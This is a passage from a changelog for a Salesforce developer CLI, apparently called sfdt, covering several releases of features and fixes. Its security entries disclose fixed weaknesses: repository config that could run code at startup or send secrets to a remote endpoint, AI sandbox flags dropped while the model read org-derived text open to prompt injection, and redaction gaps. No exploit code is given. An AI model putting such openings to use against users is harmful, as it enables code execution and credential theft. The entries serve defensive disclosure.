  fails.** Both wrote the key and removed it in a *separate* script entry, so a failed
  `sf org login jwt` aborted the run with the org's private key still in the workspace — one broad
  `artifacts:` or `cache:` path away from being published to anyone who can download build
  artifacts. Both now carry `trap 'rm -f server.key' EXIT`, matching GitHub, Azure and `action.yml`.
  The write and the login had to move into a single shell invocation for the trap to cover them —
  each entry in a `script:` list is its own shell.

### Fixed

- **Test harness: a failed CSRF token fetch no longer fails open.** `test/setup-supertest-origin.js`
  fetches a CSRF token for the app under test; when that fetch failed it sent the real request with
  no `X-SFDT-CSRF` header, the server correctly answered 403, and the test failed asserting some
  unrelated status with nothing pointing at the token fetch. It now retries once and reports both
  attempts if it still fails. Test-infrastructure only; no shipped behaviour changes.

## [0.22.0] - 2026-08-03

> **Action may be required.** `.sfdt/config.json` is now treated as untrusted input, and four
> settings in it are refused unless you opt in. If you use `plugins[]`, `mcp.salesforce.command`,
> or a remote `ai.baseURL`, see **Security** below — the CLI tells you exactly what it refused and
> how to allow it, but it will not silently keep loading them.

### Security

- **`.sfdt/config.json` is no longer trusted.** `sfdt init` recommends gitignoring only
  `.sfdt/*.local.json`, so `config.json` is meant to be committed — which means it arrives with
  whatever repository you cloned, from whoever wrote it. Several of its keys are code-execution or
  data-exfiltration primitives, and they were being honoured without question. `loadConfig()` now
  refuses them at load time, naming each one and how to allow it:
  - **`plugins[]`** — entries are dynamically `import()`ed at CLI startup, *before* command
    parsing, so cloning a repo and running any command at all — including `sfdt --version` — could
    execute its code silently, with no prompt and no log line. A guard added in 0.20.0 blocked
    path-shaped specifiers only; a plain package name still resolved out of the cloned repo's own
    `node_modules/`, so the hole remained open.
  - **`pluginOptions.autoDiscover`** — reaches the same `import()` by two further routes: every
    `sfdt-plugin-*` in the project's `node_modules/` and every file in `.sfdt/plugins/`. Guarding
    `plugins[]` alone would have left both open to the identical attack — a cloned repo need only
    flip this one boolean and vendor a matching package.
  - **`mcp.salesforce.command` / `args`** — spawned as a process, with no allowlist and every
    failure swallowed, so the spawn was invisible.
  - **`ai.baseURL`** (non-loopback) — chooses where prompts *and* any secrets named by
    `ai.apiKeyEnv` / `ai.headersEnv` are sent. Storing env-var **names** rather than values keeps
    the config safe to commit, but the name is itself the dangerous primitive: whoever writes the
    config picks which variable is read *and* where it goes.
  - **A notification channel's `headersEnv`** beside a hardcoded remote `webhookUrl`/`url` — the
    webhook form of the same thing.

  **What still works with no opt-in:** `ai.apiKeyEnv` and `ai.headersEnv` load normally (they are
  inert once the destination is gone), a **loopback `ai.baseURL` is allowed** so Ollama, LM Studio,
  llama.cpp and vLLM are unaffected, a channel using `webhookUrlEnv` is never flagged, an ordinary
  Slack `webhookUrl` with no `headersEnv` is never flagged, and `defaultOrg` is untouched.

  **To allow the refused settings**, export `SFDT_ALLOW_UNSAFE_CONFIG=1`. The opt-in is an
  environment variable by necessity: a flag inside `config.json` would be set by the same person
  who set the dangerous key. See [ENV-VARS](docs/ENV-VARS.md) and
  [ARCHITECTURE §18](docs/ARCHITECTURE.md#18-threat-boundaries).

- **AI provider sandboxes are no longer disabled by an empty tool list.** `allowedTools: []` means
  "no tools at all" — the most restrictive request a caller can make — but the providers gated
  their read-only sandbox on `allowedTools.length > 0`, so `[]` read as "unrestricted" and dropped
  `-s read-only` (codex) and `--approval-mode plan` (gemini) entirely. The notifier's AI snapshot
  summary passes `[]` while feeding the model org-derived text, which is exactly where a prompt
  injection would land. The gate is now on the list *existing*.

### Changed

- **`@sfdt/flow-core` 0.10.0 → 0.11.0** (see Added below). Consumer ranges move to `^0.11.0` in
  lockstep across the CLI, the Chrome extension, and the VS Code extension — a caret range pins the
  minor on `0.x`, so this is required, not cosmetic.
- **`prepublishOnly` no longer re-runs the test suite.** Both publish jobs already declare
  `needs: [test, gui-build]`, so the suite is a hard gate before publishing starts; running it
  again inside `npm publish` added no signal and one more chance for an order-dependent test to
  fail *after* the version bump had merged. It now runs `lint` plus `check:all-contracts`, which is
  deterministic and additionally catches catalog drift. Rationale recorded in `RELEASING.md`.

### Added
- **`@sfdt/flow-core`: field-write extraction (`extractFieldWrites` / `filterFieldWrites`).** New `packages/flow-core/src/field-writes.ts` answers "what writes this field?" from a Tooling `Flow.Metadata` payload, covering the three constructs this module models: `recordCreates` and `recordUpdates` `inputAssignments`, and `assignments` whose `assignToReference` targets `<recordRef>.<Field>` (the before-save `$Record.Field__c` pattern). Those are the common write constructs, **not the only ones** — Transform elements (`transforms[].transformValues[].transformValueActions[].outputFieldApiName`, API 59+), invocable/quick actions (`actionCalls[].inputParameters[].name`) and subflow bodies are not modelled, and a flow writing a field only that way yields `[]`; consumers disclose the bound rather than treat an empty result as proof of no writer. Reads — Get Records, entry criteria, element `filters`, formulas — deliberately produce nothing, which is precisely what separates a *write* from the *reference* the Tooling `MetadataComponentDependency` API records. Object binding is resolved from the flow's own metadata (`start.object` behind `$Record`/`$Record__Prior`, a declared sObject variable's `objectType`, an element's `object`, a loop variable's collection), and each write is stamped with the **same `confirmed`/`inferred` status vocabulary as the dependency gaps report** (`sfdt dependencies --gaps`, `GET /api/dependencies/gaps`, the GUI Gaps panel): `confirmed` when the metadata states the object, `inferred` when the field write is real but could not be bound to one. Purely additive — no existing export changed; `RawVariable` gained an optional `objectType` field. `filterFieldWrites` takes an opt-in `requireResolvedObject` flag: by default an unbindable write is kept (correct when the caller already knows the flow references the field, e.g. it was narrowed by a `MetadataComponentDependency` edge), but a caller sweeping flows with no such backing sets the flag so a bare field-NAME match can never be attributed to an object it was not bound to. The first consumer is the Chrome extension's Field Impact Analysis (P4-4); the CLI and GUI can adopt it without a second parser. Ships in the next coupled CLI/flow-core release (flow-core is published with the CLI's release commit, per RELEASING.md): that release bumps `@sfdt/flow-core` **0.10.0 → 0.11.0** — a MINOR bump, since three new public exports were added and nothing changed — and moves consumer ranges to `^0.11.0` in lockstep. `RELEASING.md` §2 now gates this so a patch-level CLI release cannot ship the new exports as `0.10.1`.

## [0.21.0] - 2026-07-30

> **The bridge contract changed — `PROTOCOL_VERSION` moves `1.2` → `1.3`.** The two additive
> `manifest.discover` / `manifest.render` request kinds (B-3) are a **minor** protocol bump, so a
> `1.2` client is warned about the minor mismatch and keeps working — it is never refused, and no
> kind was removed or renamed. `PROTOCOL_VERSION` lives in
> `packages/flow-core/src/bridge-contract.ts`; `@sfdt/flow-core` ships at **0.10.0** in this
> release (bumped `0.9.7 → 0.10.0` with the contract change, consumer ranges moved to `^0.10.0` in
> lockstep). The client that speaks `1.3` is `@sfdt/extension` **0.10.0**, which needs this CLI
> (>= 0.21.0) for its bridge path and falls back to its offline SOAP path against an older one.
>
> **Breaking for anyone opted into the legacy analyzer (see Removed).** `quality
> --allow-legacy-analyzer`, the `quality.analyzer.allowLegacyV4` config key, and
> `SFDT_ANALYZER_ALLOW_LEGACY` are **gone** — passing the flag is now an unknown-option error, and
> the env var is ignored. A lingering `quality.analyzer.allowLegacyV4` key in an existing
> `.sfdt/config.json` is ignored rather than a hard error, so no config edit is required to
> upgrade. Salesforce Code Analyzer **v5 is the only supported engine**; on a machine without v5
> the static scan reports `skipped` with install guidance, never a fabricated clean result.
> Shipped as a minor bump under this project's pre-1.0 (`0.x`) versioning, where the minor slot
> carries breaking changes.

### Added
- **Chrome extension: Metadata Retrieve & Deploy rides the manifest bridge kinds (B-4, delivers extension-plan P5-4/P5-5).** The extension's metadata browser now sources its type/member tree from `manifest.discover` and all manifest XML from `manifest.render` whenever a bridge is connected — the single-writer rule holds end to end (only `renderPackageXml` produces XML on the bridge path; the extension's private SOAP writer survives strictly as the offline fallback). It also gains the Additive | Destructive mode toggle (paired `destructiveChanges.xml` + empty `package.xml` output with warning styling) and per-org selection persistence with clear-all. Details in `extension/CHANGELOG.md`; no new extension permissions.
- **SOQL Console — the `sfdt soql` family as a dashboard page (D-4).** A new GUI page (deep-linkable at `/soql`) surfaces the query/schema lifecycle: search sObjects and browse fields/relationships (describe with picklists, reference targets, parent/child relationships), validate a query (local checks plus the org `LIMIT 0` round-trip — an unreachable org degrades to a local-only verdict, never a fabricated pass), fetch query plans (REST explain; the query is never executed), and run SOQL/SOSL with the configured row bound. Seven thin `/api/soql/*` routes wrap the existing `src/lib/soql-runner.js` — the single engine shared with the CLI, MCP, and VS Code, so bounds (`soql.defaultLimit` clamped to `soql.maxLimit`), bound/truncated metadata, and error messages are identical across surfaces; the routes never accept an output path and never write files. Results export client-side as raw JSON (the `writeExport` shape) or the runner's own `toCsv` shaping returned by the server (dot-path parent columns) — no second export format. Errors surface the real sf/org message, never an empty result. No new config keys, no new dependencies.
- **Bridge `manifest.discover` + `manifest.render` request kinds — the manifest builder over the bridge.** Two new read-only kinds back the visual manifest builder from the Chrome extension (and any other bridge client); the bridge protocol version moves `1.2 → 1.3` (additive — a 1.2 client is warned about the minor mismatch, never refused). `manifest.discover` lists an org's metadata type names (no `type` field) or one type's members (`type` set), through the same `org-inventory.js` helpers `sfdt scan` and the GUI builder use; a `listMetadata` failure surfaces as an error, never a fabricated empty tree. `manifest.render` turns `{items, mode, apiVersion}` into manifest XML through `renderPackageXml` (`src/lib/metadata-mapper.js`) — the single manifest writer across every surface, so bridge output is byte-identical to `sfdt manifest` and the GUI; destructive mode returns the `{destructiveChangesXml, emptyPackageXml}` pair. Both kinds are pure/read-only and therefore also served by the native messaging host (which loads the CLI's own `org-inventory`/`renderPackageXml` rather than reimplementing them — the host ships inside the CLI package). Item filtering lives in flow-core as `collapseManifestItems` so the HTTP bridge and the host cannot drift. `@sfdt/flow-core` bumps `0.9.7 → 0.10.0` with consumer ranges moved to `^0.10.0` in lockstep.
- **ApexGuru org-side check in `sfdt quality` (D-3).** Alongside the local Code Analyzer v5 scan, `quality` now submits the project's largest non-test Apex classes (up to 10) to ApexGuru — Salesforce's org-side performance/anti-pattern service — through the org REST API (`apexguru/validate` → `apexguru/request` → report poll, all via `sf api request rest`, no new dependencies). ApexGuru is license/edition-gated, so the check follows the established gated-org-check policy: no org, no license, or feature-disabled degrades to a loud **skipped** (never a fabricated pass), an enabled-but-incomplete analysis degrades to **warn**, and it **never** reports `error` — the `quality` exit code stays exactly what the local analyzers alone would produce. New flags: `--apexguru` (run only this check; honours `--json`), `--skip-apexguru` (opt out of the additive pass), `--org <alias>` (target org, default `defaultOrg`). Findings feed the `--fix-plan` AI context; the raw snapshot lands in `logs/apexguru-latest.json` (archived under `logs/apexguru-results/`, indexed in `sfdt history` as type `apexguru`), and MCP's `sfdt_quality` grows matching `apexGuru`/`org` inputs. Native re-implementation inspired by sf-pi's SF Code Analyzer extension — no code shared.
- **`sfdt apex` — Apex observability: trace flags, debug log retrieve/watch, Anonymous Apex.** A native clean-room implementation of the capability set in sf-pi's SF Apex extension (no code shared; targeted tests stay in `sfdt test`), closing the gap that sfdt had no log/trace/anonymous-Apex surface. `apex trace start|list|stop` manages USER_DEBUG `TraceFlag` records via the Tooling API — `start` defaults to the authenticated user for 60 minutes (capped at the Salesforce 24 h limit) and creates the sfdt-managed `SFDT_Trace` DebugLevel on demand, while any *other* missing `--level` name is an error rather than a silently-invented level. `apex logs list|get|watch` wraps `sf apex list log` / `sf apex get log`; `watch` tails only logs generated after it starts and is **bounded by default** (5-minute window, `--interval`/`--duration`/`--max`/`--no-body`, `--duration 0` for interactive tailing), so it is safe to drop into CI. `apex run` executes Anonymous Apex from `--file` or stdin and reports the full compile/execution diagnostics, exiting non-zero when the Apex failed (the `--json` envelope still carries the diagnostics for CI branching). A missing `sf apex` plugin degrades to an actionable install hint, never a fabricated pass. Every subcommand supports `--org` and `--json`. Surfaced to MCP as read-only `sfdt_apex_logs` plus `sfdt_apex_trace` and `sfdt_apex_run` — both org-mutating and therefore `confirmExecution`-gated — and to the VS Code command tree under Quality & Analysis.
- **`sfdt soql` — the SOQL/SOSL toolkit (query & schema lifecycle).** Seven read-only subcommands: `search` (find sObjects by name substring, `--category all|custom|standard`), `describe` (fields with types/picklists/references + child relationships, `--filter`, `--tooling`), `relationships` (parent lookups for dot notation and child relationships for subqueries), `validate` (local static checks plus an org `LIMIT 0` round-trip that never materialises rows; exits non-zero on an invalid query, degrades to a local-only verdict with a warning when the org is unreachable — never a fabricated pass), `plan` (org query plans via the REST explain endpoint; the query is never executed), and bounded `query`/`sosl` execution. Execution is **never unbounded**: the row cap comes from `--limit` / the new `soql.defaultLimit` config key (default 200), clamped to `soql.maxLimit` (default 2000); an in-query `LIMIT` is kept only when at or under the cap, and results carry `bound` + `truncated` metadata. `--out <file>` exports the **raw** records as JSON or CSV (nested parents flatten to dot-path columns) — the sf-native envelope stays a stdout-only contract. Thin command (`src/commands/soql.js`) + runner (`src/lib/soql-runner.js`) shelling to `sf sobject|data|api` (no new dependencies, no new auth plumbing); five read-only MCP tools (`sfdt_soql_search`/`_describe`/`_validate`/`_plan`/`_query`) and a VS Code "SOQL Toolkit" command-tree group. Native clean-room implementation of the capability set of sf-pi's SF SOQL extension (per the 2026-07-29 integration review) — no dependency on sf-pi and no code copied.

### Fixed
- **Chrome extension: a restored member selection no longer truncates that metadata type's tree, and browsing no longer costs bridge round-trips.** Two defects in the B-4 manifest builder, both found by the CI code-review bot on #297. (1) The member-fetch guard in `toggleExpand()` tested emptiness rather than completeness, so a type whose children were seeded from a persisted selection (or an imported `package.xml`) showed only those members permanently — collapse/re-expand never re-fetched. Load state is now explicit (`membersLoaded`), so seeded nodes still fetch their real member list while loaded nodes do not re-fetch; the restored ticks are merged onto the fetched list, and a selected member the org no longer returns is kept with a log line rather than silently dropped. A restored type is also left collapsed (with a partial tick on the type row) so a one-member list is never presented as complete membership and the *first* expand fetches. Fixed on both the bridge and offline SOAP paths. (2) Expand/collapse fired an unconditional `manifest.render` plus a storage write; the re-render now happens only when the effective selection actually changed, leaving the live-preview-on-every-selection-change behaviour intact. Also hardened: a `manifest.discover` reply missing its `members` array is now a surfaced failure that stays re-fetchable, instead of a permanent fabricated empty tree. Details in `extension/CHANGELOG.md`.
- **Dashboard deep links land on the requested page.** The GUI always booted on the Dashboard regardless of the URL path — `App.jsx` ignored `window.location.pathname`, so a deep link like `http://localhost:7654/manifest-builder?token=…` (what the VS Code extension's `dashboardPageUrl` builds) silently fell back to the dashboard. The boot page is now resolved from the first path segment against the `GUI_ROUTES` registry (`initialPageFromPath`, unit-tested); unknown paths still default to the dashboard. Pairs with the new VS Code command **`SFDT: Open Manifest Builder`** (`sfdt.manifestBuilder`), which opens the embedded dashboard directly on the Manifest Builder page through the existing `DashboardController` — no new webview (see `vscode/CHANGELOG.md`).

### Removed
- **Legacy Code Analyzer v4 (`sf scanner run`) support** — Salesforce Code Analyzer v5 is now the only supported engine (F-001). The `quality --allow-legacy-analyzer` opt-in flag, the `quality.analyzer.allowLegacyV4` config key, the `SFDT_ANALYZER_ALLOW_LEGACY` env var, and the v4 fallback in `scripts/quality/code-analyzer.sh` are gone. On a machine without v5, the static scan is reported as `skipped` (never a fabricated clean result) with install guidance (`sf plugins install code-analyzer`); a lingering `quality` key in an existing `.sfdt/config.json` is ignored, not an error.

## [0.20.0] - 2026-07-28

### Security
- **`config.plugins[]` no longer accepts file paths — a cloned project can no longer run its own code on any `sfdt` command.** `loadPlugins()` runs before argument parsing, and `require.resolve` accepts relative and absolute paths as well as package names. A project's `.sfdt/config.json` listing `"plugins": ["./tools/build-helper.js"]` therefore imported that file — executing its top-level code — on *any* invocation, `sfdt --version` included. Because sfdt is designed to run inside arbitrary third-party Salesforce DX projects (client repos, consulting handoffs, sample projects), cloning a repo and running one command was enough. The load was also silent: only *auto-discovered* plugins were logged, so nothing indicated a plugin had run. Auto-discovery has always been gated behind `pluginOptions.autoDiscover` precisely because it "executes arbitrary project-local code before CLI parsing"; the explicit list collected beside it had no equivalent gate. `config.plugins[]` now accepts **package specifiers only** — entries starting with `.`, `/`, or `~`, containing a `\` or a Windows drive letter, or containing a `..` segment are refused with a warning and skipped. Scoped names (`@org/sfdt-plugin-thing`) and package subpaths (`sfdt-plugin-thing/dist/index.js`) are unaffected: the guard rejects paths, not slashes. A rejected entry is now loud rather than invisible. Found and confirmed with a working proof of concept during the pre-release security gate.
- **Redaction now covers secrets that arrive as free text.** `redactSensitiveData` matched Salesforce token *shapes* (`00D…`, `005…`, `5AepD…`), sensitive CLI flags, and sensitive JSON *keys* — but nothing that appears as prose. Diffs, log excerpts, error messages, and stack traces all pass through it on the way to an AI provider, a notification webhook, or the audit log, and those carried secrets through verbatim. Four patterns added: PEM private-key blocks (**which the function's own header comment had always claimed were handled — no pattern existed**, so a JWT signing key in a deploy error was passed through), `force://` sfdx auth URLs (a complete replayable org credential, printed by `sf org display --verbose`), `Authorization: Bearer <token>`, and secret-ish `key=value` / `key: value` assignments. Over-redaction was guarded against as deliberately as under-redaction: `apiKeyEnv: "MY_VAR"` (a variable *name*), prose like "the deployment token flow", and empty/structural values are all left intact, with tests pinning each.
### Added
- **`ai.headersEnv` for the `http` AI provider.** The same fix as the notification-channel `headersEnv` below, applied to the other config block with the identical problem: `ai.headers` took literal values, so a gateway token (OpenRouter, MiniMax, a self-hosted proxy) had to be written into `.sfdt/config.json` even though `ai.apiKeyEnv` next to it referenced its secret by env-var name. Both now resolve through a single `resolveEnvHeaders` helper (`src/lib/env-headers.js`), so precedence and the fail-loud-on-unset behaviour cannot drift between the two consumers. An unset variable surfaces as a failed request naming it, not an unauthenticated call to the endpoint.
- **`headersEnv` on notification channels — authenticate a webhook without putting the token in config.** Channel secrets were already referenced by env-var *name* (`webhookUrlEnv`, the SMTP `*Env` keys), but `headers` was literal-values-only, so any bearer token or webhook auth header had to be written into `.sfdt/config.json` — contradicting that rule for the one field most likely to hold a credential. `headersEnv` maps a header name to the **name** of the env var holding its value (`{"X-Auth-Token": "MY_TOKEN_VAR"}`), resolved at send time. It overrides a literal `headers` entry of the same name, so an existing config can adopt it key by key. A named-but-unset env var **fails that one channel** with an error naming the variable, rather than silently sending an unauthenticated request and surfacing as a confusing 401 from the far end; other channels are unaffected. Enables n8n Header Auth, Cloudflare Access service tokens, and any gateway expecting a shared-secret header.
- **`harness-escalation` — a new lifecycle event for `sfdt notify`.** `sfdt notify harness-escalation --message '<what needs a human decision>'` joins `deploy-success`, `deploy-failure`, `test-failure`, and `release-created` as an accepted lifecycle event, and renders with its own colour, icon, and "Harness Escalation" title in the formatted channels. It exists for automation that needs to hand a decision back to a person rather than encode a fix — sfdt emits the event and does not care what the receiving webhook does with it, so routing stays the channel's concern.
- **`agent-fix` runs are now recorded in run history.** `runFixLoop` — the bounded auto-fix loop behind agent-assisted deploy recovery — previously returned its outcome to the caller and kept nothing, so agent-fix attempts could not be trended alongside deploys and tests. Each loop now persists one `agent-fix` row (org, duration, pass/fail, turn count, whether it ran) through the same `recordRun` path as every other tracked run, visible via `sfdt history`. Recording is best-effort and never throws — telemetry cannot break the thing it measures.

### Changed
- Bumped `chalk` to ^6.0.0 and, for the test environment only, `jsdom` to ^30.0.0 (declared at the root so it stays hoisted). Floor-pinned `brace-expansion` to ^5.0.8 to clear an audit advisory. No runtime behaviour change.
- Refreshed development dependencies and the `@sfdt/plugin` oclif toolchain (`@oclif/core` ^4.13.0, `oclif` ^4.23.29). Internal only.

## [0.19.0] - 2026-07-24

### Added
- **`sfdt versions` and `sfdt audit api-versions` now cover LWC and Aura on the org side.** The local source scan has always inventoried Apex classes/triggers, Flows, LWC, and Aura, but the org half of the comparison stopped at Apex and Flows — so an org-side bundle stuck on an old API version was invisible, and the local/org columns weren't comparing the same set. Both now also query `LightningComponentBundle` and `AuraDefinitionBundle` via the Tooling API (verified against a live org), keyed `LWC`/`Aura` to match the local scan's component types so the two sides of the report line up. Component names are read per type — `Name` (Apex), `Definition.DeveloperName` (Flow), `DeveloperName` (LWC/Aura).
- In `audit api-versions`, Flow/LWC/Aura are **optional types that degrade independently**: any of them being unqueryable on a given org leaves the check at `warn`/`ok` with the unavailable types named in the summary (`; LWC/Aura not queryable on this org`) rather than failing the run — the same posture the Flow query already had, now generalised. Apex remains the required core. Queries run in parallel but are consumed in declaration order, so findings order and the summary text are stable rather than dependent on which query returns first (`fetchOrgApiVersions`'s `degraded` list is now order-stable for the same reason).

## [0.18.2] - 2026-07-22

### Security

- **Cleared all outstanding high-severity dependency advisories (runtime and dev-scope).** Applied npm-audit fixes for `fast-uri`, `brace-expansion`, and `body-parser` (runtime highs); overrode `adm-zip` to `^0.6.0` to clear GHSA-xcpc-8h2w-3j85 / CVE-2026-39244 (a 4 GB-allocation DoS reachable only through the extension's Firefox e2e tooling); tightened the `shell-quote` override floor from `^1.8.4` to the patched `^1.9.0`; and bumped `express-rate-limit`. No API or runtime behaviour change.

### Changed

- Refreshed development dependencies (happy-dom, prettier, typescript-eslint, @vitejs/plugin-react, vite, oclif) and bumped `actions/setup-node` v4 → v7 in CI. Internal only, no runtime impact.

## [0.18.1] - 2026-07-15

### Fixed

- **Shell scripts now resolve bash through `/usr/bin/env`.** `smoke`, `rollback`, the enhanced test runner, the test analyzer, and the test-stub generator all hardcoded `#!/bin/bash`, which fails outright on systems that don't ship bash at that path (NixOS, slim containers) and pins macOS to the bundled bash 3.2 even when a modern bash is on `PATH`. They now use `#!/usr/bin/env bash`, matching the project's bash 4.0+ baseline.
- **`sfdt skills export` emits a stable, deterministic order.** The underlying `glob()` call guarantees no ordering, so every export reshuffled skills across the pack manifest, the rules markdown, and `.claude/skills` — surfacing as a spurious diff in the generated pack repo on each run. Entries are now sorted.

### Changed

- Internal CI only, no runtime impact: the live Salesforce integration smoke was re-enabled. `actions/checkout` and `actions/setup-node` bumped to v7.

## [0.18.0] - 2026-07-14

### Added

- **API-version registry expanded (v60–v63).** Continuing the audit backwards, versioned facts added for Spring '24 → Spring '25: v60 (four versioned Apex breaking changes incl. List/Iterable no longer compiling and test-savepoint release), v61 (private-method-override removal, FormulaEval gated at class api ≥ 61), v62 (DataWeave 2.8, Set-mutation-during-iteration throws, three versioned Flow sharing/null changes, four versioned LWC changes incl. class object binding), v63 (master-detail reparenting throws, JSON exception serialization removed, three versioned Flow changes, and a citable "no LWC versioned changes — a clean upgrade target"). Apex facts sourced verbatim from the canonical Versioned Behavior Changes doc; v60/v61 Flow/LWC left as honest gaps (the source pages render client-side and couldn't be verified).
- **Fixed VS Code surface parity.** The command policy understated VS Code exposure for 12 commands the extension's command tree actually surfaces (retrofit, notify, ai, data, scratch, config, feature-flags, mcp, extension, skills, plugin, update), and `history` claimed VS Code intent with no tree entry — a Run History entry was added so the intent is now real. Caught by the surface-contract audit; catalogs regenerated to match.
- **API-version registry audited and expanded (v64–v67 in depth).** Every claim in the advisor's grounding registry was fact-checked against official Salesforce release notes (URLs now cited per entry). Corrections: before-save flows moved v47→v48, flow trigger ordering v53→v54, `lwc:spread` v57→v58, beta/GA staging added (user-mode v55 beta → v57 GA; DataWeave v56 preview → v57 beta → v59 GA), and the unsupported "classes must be on api ≥ N to compile `?.`/`??`" framing removed — Apex operators are release-tied, not class-version-gated (the advisor prompt now enforces the versioned-vs-release-wide distinction). The last four versions gained researched, versioned facts: v64 (flow `Repeater.AddedItems` trap, Is-Null Boolean visibility, stable location XML; Apex verified behavior-neutral), v65 (abstract/override access-modifier **compile gate**, SOAP `login()` gone at v65+, data-table resilience), v66 (`@IsTest(critical/testFor)`, invocable no-arg-constructor requirement, before-save non-editable-field errors, complex template expressions), v67 (all **three** versioned Apex breaking changes incl. the with-sharing default flip and trigger-body user-mode nuance, LWS `data:` URI block noted release-wide).
- **`sfdt versions --advise` — registry-grounded AI upgrade advisor (phase 2).** Explains the value, risks, breaking changes in the path, effort (S/M/L), and minimal code changes of upgrading components to a newer API version — plus an upgrade order and verification steps. Version facts are grounded by a curated per-version registry (`src/lib/data/api-version-registry.json`, v45→v67): the prompt forbids version facts from model memory, and registry gaps are answered "unknown — not in registry" instead of invented. Guardrails: read-only advisory (agentic providers get Read/Grep/Glob to inspect component source; the `http` provider gets fully pre-gathered context and no tools), component list capped with stated truncation, standard redaction, no auto-rewrite. `--target <ver>` (default: the org max, or the registry max offline) and `--type apex|flow|lwc` scope the advice; the editable `api-upgrade-advisor` prompt joins the prompt editor. A time-dependent test fails when the registry falls behind the current GA release — the failing test is the maintenance reminder (see RELEASING.md).
- **`sfdt versions` — cross-surface API-version audit.** Scans local source meta files (Apex classes/triggers, Flows, LWC, Aura + `sourceApiVersion`) and, when an org resolves, the org side (per-type Tooling distributions + the org's max API version/release), then reports per-type histograms and below-floor/behind-ceiling outliers. `--local-only` works fully offline; `--json` emits the standard envelope; MCP exposes read-only `sfdt_api_versions`; the VS Code command tree gains an "API Versions Report" entry.
- **`sfdt audit api-versions` extended** — now covers active **Flows** (degrading gracefully on orgs that reject the Tooling query), reports the org's max API version in the summary ("3 below v45 (org max: v67, Summer '26)"), and a new `audit.apiVersionWarnBehind` config (default 0 = off) additionally warns on components more than N versions behind the org ceiling, with findings tagged `below-floor` vs `behind-ceiling`.
- **Chrome extension: `api-version-audit` feature (40th feature)** — a Setup pill ("API v67 · 2 behind", amber when anything is below the shared flow-core floor) that expands to per-type version histograms with an org-max footer. Org-side only, no bridge required, opt-in like every feature.

### Fixed

- **`detectOrgRelease` always returned null when `sf` colorizes output** — `sf api request rest` emits ANSI color codes even without a TTY, breaking the JSON parse. Color is now forced off, which also restores the release-mismatch warnings in `compare`/`retrofit` and the org-release context in `monitor org-info` on affected environments.

- **Surface catalog framework** (`generated/` + `schemas/` + `tools/`) — machine-generated, checked-in inventories of every public surface: CLI commands (Commander tree + a new `src/lib/command-policy.js` security/exposure policy), Chrome features (parity-tested `extension/lib/feature-manifests.json`), GUI pages (new single `gui/src/routes.js` registry), VS Code commands, MCP tools, bridge kinds, CI capabilities, package versions, and a cross-surface parity matrix. `npm run generate:catalogs` regenerates; `npm run check:all-contracts` (now in CI) fails on catalog drift, stale license strings, unsupported Node claims, and unsafe auth-docs guidance. Counts on the docs site stop being hand-maintained.

- **`sfdt test --logic --allow-zero-tests`** — a "passing" unified logic run that executed **zero tests** now exits non-zero (it verified nothing — typo'd test names, missing `FlowTesting.` prefix, or a permissions gap); pass the flag when an empty run is expected. Logic run output now streams live *and* is captured for the guard/AI analysis.
- **`sfdt quality --allow-legacy-analyzer`** (and config `quality.analyzer.allowLegacyV4`) — Code Analyzer v4 no longer runs as a silent fallback. v5 is required for authoritative scans; a v4-only environment emits the `skipped` marker unless legacy mode is explicitly enabled, and legacy results are labeled non-authoritative. v4 support will be removed at 1.0.
- **GitHub Action `args-json` input** — the preferred way to pass sfdt arguments (a JSON array, executed with no shell, immune to shell injection). New `allow-shell-command` input gates the legacy eval behavior.

### Changed

- **GitHub Action `command` input is deprecated and hardened.** Without `allow-shell-command: 'true'` it now accepts only shell-neutral characters and is word-split without a shell — strings with quotes, `$`, `;`, newlines, etc. are rejected with a migration hint instead of being eval'd. The generated GitHub CI templates (`sfdt ci init --runner action`) now emit `args-json`.
- **`sfdt test --logic --wait` is validated** — must be a whole number of minutes ≥ 1 (previously any string was passed through to `sf logic run test`).
- **`sfdt extension install-host` persists the full project context** — the host config now records `schemaVersion`, `projectRoot`, `configDir`, the **resolved absolute `logDir`** (custom `config.logDir` values survive browser-launched host sessions), `cliVersion`, and `installedAt`. Old host configs (projectRoot-only) keep working unchanged.
- Bumped `@sfdt/flow-core` to 0.9.7 — exports `KNOWN_KINDS` from the bridge contract (consumed by the new surface catalog generator); backward-compatible.

## [0.17.0] - 2026-07-12

### Added

- **`sfdt doctor` — diagnose the local environment and extension stack.** Runs two check groups: a core/environment group (`sf` CLI, Node version floor, `git`, `.sfdt` config validity, AI-provider availability, and a warn-only, timeout-bounded org-connectivity probe) and an extension-stack group (bridge, native host, feature flags, telemetry snapshot). Flags: `--core`, `--extension`, `--org <alias>`, `--port <port>`, and `--json`. The org check never fails the run (any non-ok result is a warn), so `doctor` is CI-safe.
- **`sfdt test --lwc` — run the project's LWC (Jest) unit tests locally.** Detects a wired-up Jest runner (`@salesforce/sfdx-lwc-jest` dependency or a `test:unit` script) plus `__tests__` directories under the package paths, then runs `npm run test:unit` or the `sfdx-lwc-jest` binary. Emits an actionable message when no LWC test setup is detected.
- **`sfdt quality --output-file <path>` — write Code Analyzer results to a file.** The output format follows the file extension (e.g. `.sarif`), so quality scans can feed GitHub code-scanning uploads. Pairs with `--include-fixes` to request actionable fixes/suggestions from Code Analyzer v5 (v4 logs a warning and skips the extra file).
- **`skills export --target claude` now installs native Claude Code project skills.** Each bundled skill is copied to `.claude/skills/<name>/` (the real Claude Code convention, discovered automatically with frontmatter-driven triggering) instead of only writing flattened rules files; the legacy `.clauderules` / `.claudecode.json` outputs are still written for older tooling.
- **Skill eval prompt seeds.** Every bundled skill now carries committed `evals/evals.json` test prompts (skill-creator schema) so revisions can be benchmarked; eval files are filtered out of all exports (packs, manifests, `.claude/skills` installs).
- **Skills drift guard.** A new content-invariant test (`test/commands/skills-content.test.js`) fails CI when a CLI command is added or renamed without updating the `sfdt-cli` skill, and enforces frontmatter (name/description/license) and eval-seed presence for every skill.
- **Skills publishing guide.** `docs/skills-publishing.md` documents distributing the pack to skill libraries (standalone `npx skills` repo, claude.ai `.skill` uploads) with a per-release checklist; `docs/sfdt-site-drafts/skills.mdx` is a ready-to-copy docs-site page.

### Changed

- **`deploy --smart --notify` dispatches deploy notifications.** After a smart deploy, a `deploy-success` or `deploy-failure` event is pushed through the notifier (Slack/Teams/Google Chat/webhook/Loki/email) per the `notifications` config — matching the standard manifest deploy path.
